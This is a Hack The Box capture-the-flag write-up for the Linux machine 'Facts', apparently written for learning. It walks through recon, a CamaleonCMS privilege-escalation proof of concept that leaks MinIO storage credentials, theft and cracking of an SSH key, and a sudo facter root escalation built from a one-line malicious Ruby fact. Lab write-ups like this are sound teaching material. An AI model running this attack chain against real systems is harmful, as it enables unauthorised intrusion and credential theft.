# Hack The Box — Facts
![](images/1.png)

**Platform:** Hack The Box  
**Difficulty:** Easy  
**Operating System:** Linux

## Overview

Facts is an Easy-rated Linux machine on Hack The Box. The attack begins with an authenticated vulnerability in CamaleonCMS, which allows privilege escalation within the CMS and exposes credentials used by its MinIO storage backend.

Using those credentials, we can enumerate an S3 bucket and retrieve an encrypted SSH private key. After recovering its passphrase, we gain SSH access as `trivia`. Finally, a sudo-permitted `facter` binary can be abused through a custom Ruby fact to obtain root access.

## Attack Path

```text
Reconnaissance
      |
      v
Port 80 — CamaleonCMS 2.9.0
Port 54321 — MinIO S3 API
      |
      v
CVE-2025-2304
Authenticated CMS privilege escalation
      |
      v
Extract MinIO credentials
      |
      v
Enumerate S3 buckets
      |
      v
Download encrypted SSH private key
      |
      v
ssh2john + John the Ripper
      |
      v
Passphrase recovered: dragonballz
      |
      v
SSH access as trivia
      |
      v
sudo -l — /usr/bin/facter
      |
      v
Malicious custom Ruby fact
      |
      v
Root shell
```

## 1. Reconnaissance

### Configure `/etc/hosts`

First, I added the target machine's IP address to the local hosts file.

On the attacker machine:

```bash
iamwhoiam@stp369:~$ echo "<TARGET_IP> facts.htb" | sudo tee -a /etc/hosts
```

### Port Scanning

I performed a full TCP scan to identify open ports before running service detection.

**Phase 1 — Full port discovery**

```bash
iamwhoiam@stp369:~$ sudo nmap -p- --open -Pn --min-rate 5000 -oA ports -vvv facts.htb
```

**Phase 2 — Service and version enumeration**

Extract the open port numbers:

```bash
iamwhoiam@stp369:~$ grep -oP '\d+/open' ports.gnmap | cut -d'/' -f1 | sort -u | tr '\n' ',' | sed 's/,$//' > ports.txt
```

Run service detection and default scripts against the discovered ports:

```bash
iamwhoiam@stp369:~$ sudo nmap -sCV -p$(cat ports.txt) -Pn -oA scan -vvv facts.htb
```

The scan revealed the following services:

| Port | Service | Information |
|---|---|---|
| 22 | SSH | OpenSSH 9.9p1 Ubuntu |
| 80 | HTTP | nginx 1.26.3, redirects to `facts.htb` |
| 54321 | HTTP | Golang net/http, MinIO S3 API |

**Note:** Port 54321 returned S3-related response headers, indicating that the service was likely MinIO. I kept this service in mind and started investigating the web application on port 80.

## 2. Web Enumeration — CamaleonCMS

The website hosted a blog containing various facts. I began by checking for accessible directories using Gobuster.

```bash
iamwhoiam@stp369:~$ gobuster dir -u http://facts.htb -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt
```

Among the discovered paths were:

```text
/admin       (Status: 302) [--> http://facts.htb/admin/login]
/robots      (Status: 200)
/search      (Status: 200)
```

The `/admin` endpoint redirected to the CMS login page.

I registered an account and accessed the administration panel. The application was identified as **CamaleonCMS version 2.9.0**.

Initial checks of the search functionality and comment section did not reveal an exploitable SQL injection or XSS vulnerability. The authenticated CMS panel appeared to be the more promising attack surface.

## 3. CMS Exploitation — CVE-2025-2304

### Vulnerability Overview

CVE-2025-2304 affects CamaleonCMS and allows an authenticated user to escalate their privileges. The vulnerability can also expose configured S3 storage credentials.

Since I had already obtained a valid CMS account, I used the public proof of concept to test the vulnerability.

### Execute the Proof of Concept

Run the exploit from the attacker machine:

```bash
iamwhoiam@stp369:~$ python exploit.py -u http://facts.htb -U <CMS_USERNAME> -P '<CMS_PASSWORD>' -e
```

The exploit confirmed authentication, temporarily elevated the account's role, and retrieved the storage configuration.

Relevant output:

```text
[+] Camaleon CMS Version 2.9.0 PRIVILEGE ESCALATION (Authenticated)
[+] Login confirmed
   User ID: 5
   Current User Role: client

[+] Loading PRIVILEGE ESCALATION
   User ID: 5
   Updated User Role: admin

[+] Extracting S3 Credentials
   s3 access key: [REDACTED_ACCESS_KEY]
   s3 secret key: [REDACTED_SECRET_KEY]
   s3 endpoint: http://localhost:54321

[+] Reverting User Role
```

The exploit successfully exposed the MinIO access key, secret key, and endpoint.

The endpoint matched the MinIO service discovered during the initial port scan.

## 4. MinIO Enumeration — Port 54321

### Understanding MinIO and S3

MinIO is an open-source object storage server that supports the Amazon S3 API.

S3 organizes stored objects inside containers called **buckets**. Although bucket contents can appear to have directory structures, the objects are stored using keys that represent their names and paths.

Because the CMS exposed valid storage credentials, I used the AWS CLI to communicate with the MinIO service.

### Configure AWS CLI

Create a separate AWS CLI profile for the target:

```bash
iamwhoiam@stp369:~$ aws configure --profile facts
```

Enter the credentials recovered from the CMS exploit:

```text
AWS Access Key ID:     <S3_ACCESS_KEY>
AWS Secret Access Key: <S3_SECRET_KEY>
Default region name:   us-east-1
Default output format: json
```

### Enumerate Available Buckets

List the buckets using the discovered endpoint:

```bash
iamwhoiam@stp369:~$ aws --endpoint-url http://facts.htb:54321 s3 ls --profile facts
```

The server returned:

```text
2025-09-11 14:06:52 internal
2025-09-11 14:06:52 randomfacts
```

There were two buckets: `internal` and `randomfacts`.

The `randomfacts` bucket contained blog-related images, so I focused on the `internal` bucket.

### Inspect the Internal Bucket

List its contents recursively:

```bash
iamwhoiam@stp369:~$ aws --endpoint-url http://facts.htb:54321 s3 ls s3://internal --profile facts --recursive | grep -v ".bundle"
```

The output included several files that resembled a Linux user's home directory:

```text
2026-01-08 19:45:13        220 .bash_logout
2026-01-08 19:45:13       3900 .bashrc
2026-01-08 20:01:43          0 .cache/motd.legal-displayed
2026-01-08 19:47:17         20 .lesshst
2026-01-08 19:47:17        807 .profile
2026-04-05 09:40:42         82 .ssh/authorized_keys
2026-04-05 09:40:42        464 .ssh/id_ed25519
```

The most interesting discovery was the SSH private key stored under `.ssh/id_ed25519`.

## 5. Retrieve and Crack the SSH Private Key

### Download the Private Key

I downloaded the private key from the `internal` bucket:

```bash
iamwhoiam@stp369:~$ aws --endpoint-url http://facts.htb:54321 s3 cp s3://internal/.ssh/id_ed25519 ./id_facts --profile facts
```

The key was encrypted with a passphrase, so it could not be used immediately.

### Verify the Key Fingerprint

Before attempting to crack the passphrase, I checked whether the downloaded private key matched the public key stored in `authorized_keys`.

First, inspect the private key using SSH debug output:

```bash
iamwhoiam@stp369:~$ ssh user@facts.htb -i id_facts -v 2>&1 | grep "SHA256"
```

The output contained:

```text
debug1: Will attempt key: id_facts ED25519 SHA256:0xSRbpy4LiOAzTaFhtsPGRP6n6OmHo5BN7HPTp3T5uY explicit
```

Next, download the corresponding public key file:

```bash
iamwhoiam@stp369:~$ aws --endpoint-url http://facts.htb:54321 s3 cp s3://internal/.ssh/authorized_keys ./authorized_keys --profile facts
```

Calculate its fingerprint:

```bash
iamwhoiam@stp369:~$ ssh-keygen -l -f authorized_keys
```

Output:

```text
256 SHA256:0xSRbpy4LiOAzTaFhtsPGRP6n6OmHo5BN7HPTp3T5uY no comment (ED25519)
```

Both fingerprints matched, confirming that the downloaded private key corresponded to the public key in `authorized_keys`.

### Convert the Key for John the Ripper

To recover the passphrase, I converted the encrypted SSH key into a format supported by John the Ripper.

```bash
iamwhoiam@stp369:~$ ssh2john id_facts > hash
```

Run John with the RockYou wordlist:

```bash
iamwhoiam@stp369:~$ john hash --wordlist=/usr/share/wordlists/rockyou.txt
```

John successfully recovered the passphrase:

```text
dragonballz      (id_facts)

1g 0:00:01:41 DONE
```

<text>**Recovered passphrase:** `dragonballz`</text>

### Identify the SSH User

After recovering the passphrase, I changed the private key permissions and extracted its public key.

```bash
iamwhoiam@stp369:~$ chmod 600 id_facts
```

```bash
iamwhoiam@stp369:~$ ssh-keygen -y -f id_facts
```

Enter the passphrase when prompted:

```text
Enter passphrase:
```

The resulting public key contained this comment:

```text
ssh-ed25519 AAAAC3...ohxpLN trivia@facts.htb
```

This revealed the username associated with the key: `trivia`.

## 6. Initial Access — SSH as trivia

With the username and passphrase identified, I connected to the target using the recovered private key.

```bash
iamwhoiam@stp369:~$ ssh trivia@facts.htb -i id_facts
```

Enter the passphrase:

```text
dragonballz
```

The SSH login was successful.

### Retrieve the User Flag

The original notes identify the user flag location as `/home/william/user.txt`.

From the `trivia` session:

```bash
trivia@facts:~$ cat /home/william/user.txt
```

The user flag was successfully retrieved.

## 7. Privilege Escalation — Abusing Facter

### Check sudo Permissions

After obtaining access as `trivia`, I checked the commands available through sudo.

```bash
trivia@facts:~$ sudo -l
```

The relevant output was:

```text
User trivia may run the following commands on facts:
    (ALL) NOPASSWD: /usr/bin/facter
```

This meant that the user could execute `/usr/bin/facter` with elevated privileges without supplying a password.

### Understanding Facter

Facter is a system information collection utility written in Ruby and commonly used with Puppet.

It supports custom facts through Ruby files. By supplying a custom directory with the `--custom-dir` option, Facter loads and executes the fact definitions contained in that directory.

Since the binary was permitted through sudo, I investigated whether a custom fact could execute a command with root privileges.

### Create a Malicious Custom Fact

First, create a directory to hold the custom Ruby fact:

```bash
trivia@facts:~$ mkdir /tmp/exploit
```

Create a Ruby file that executes `/bin/bash`:

```bash
trivia@facts:~$ echo "Facter.add(:shell) do setcode do system('/bin/bash') end end" > /tmp/exploit/shell.rb
```

### Execute Facter as Root

Run Facter with the custom directory through sudo:

```bash
trivia@facts:~$ sudo /usr/bin/facter --custom-dir=/tmp/exploit
```

The custom fact executes the command, providing a root shell.

Verify the current identity:

```bash
root@facts:/tmp/exploit# id
```

Root access was successfully obtained.

## 8. Retrieve the Root Flag

Read the root flag:

```bash
root@facts:/tmp/exploit# cat /root/root.txt
```

The machine was fully compromised.
![](images/2.png)

## 9. Attack Chain Summary

| # | Stage | Tool / Technique | Result |
|---|---|---|---|
| 1 | Reconnaissance | Nmap | Discovered ports 22, 80, and 54321 |
| 2 | Web enumeration | Gobuster | Identified CamaleonCMS |
| 3 | CMS exploitation | CVE-2025-2304 | Obtained MinIO credentials |
| 4 | Storage enumeration | AWS CLI | Discovered the `internal` bucket |
| 5 | Credential extraction | S3 object download | Retrieved encrypted SSH private key |
| 6 | Passphrase recovery | `ssh2john`, John | Recovered `dragonballz` |
| 7 | Initial access | SSH | Logged in as `trivia` |
| 8 | Privilege enumeration | `sudo -l` | Found unrestricted Facter execution |
| 9 | Privilege escalation | Custom Ruby fact | Obtained root shell |

## Conclusion

Facts demonstrates how a weakness in a web application can expose credentials that lead to further compromise of the underlying infrastructure.

The authenticated CamaleonCMS vulnerability revealed MinIO credentials, which allowed access to an internal storage bucket containing an encrypted SSH private key. Recovering the key's passphrase provided access as `trivia`. Finally, abusing the sudo permission assigned to Facter allowed execution of a custom Ruby fact and resulted in root access.

### Security Lessons

- Keep web applications and CMS platforms updated.
- Restrict access to administrative functionality and enforce appropriate authorization checks.
- Avoid exposing storage credentials through application endpoints.
- Apply least-privilege access controls to object storage buckets.
- Protect SSH private keys with strong passphrases and avoid storing them in shared or exposed storage.
- Carefully review commands permitted through sudo, especially interpreters and tools capable of loading custom code.
- Restrict custom plugin and fact loading to trusted directories.

**Disclaimer:** This write-up is intended for educational purposes and authorized penetration-testing environments such as Hack The Box. Never test these techniques against systems without explicit permission.
